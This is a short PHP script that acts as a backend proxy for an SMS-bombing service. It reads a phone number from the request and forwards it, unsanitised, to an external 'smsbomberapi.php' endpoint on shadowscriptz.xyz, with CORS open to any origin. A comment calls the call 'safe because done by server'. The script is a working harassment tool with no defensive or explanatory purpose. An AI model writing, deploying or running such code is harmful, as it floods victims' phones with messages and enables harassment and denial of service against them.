<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Headers: *");
header("Access-Control-Allow-Methods: GET, POST");
header("Content-Type: application/json");

// Check phone
if(!isset($_GET["number"])) {
    echo json_encode(["error" => "Phone number missing"]);
    exit;
}

$number = $_GET["number"];
$count = isset($_GET["count"]) ? $_GET["count"] : 1;

// -------- YOUR REAL API GOES HERE --------
// Example:
// $api = "https://your-real-api.com/send?number=$number&count=$count";

$api = "https://shadowscriptz.xyz/shadowapisv4/smsbomberapi.php?number=${number}";  
//------------------------------------------

// API CALL (safe because done by server)
$response = file_get_contents($api);

// Return response to frontend
echo json_encode([
    "status" => "ok",
    "sent_to" => $number,
    "api_response" => $response
]);
?>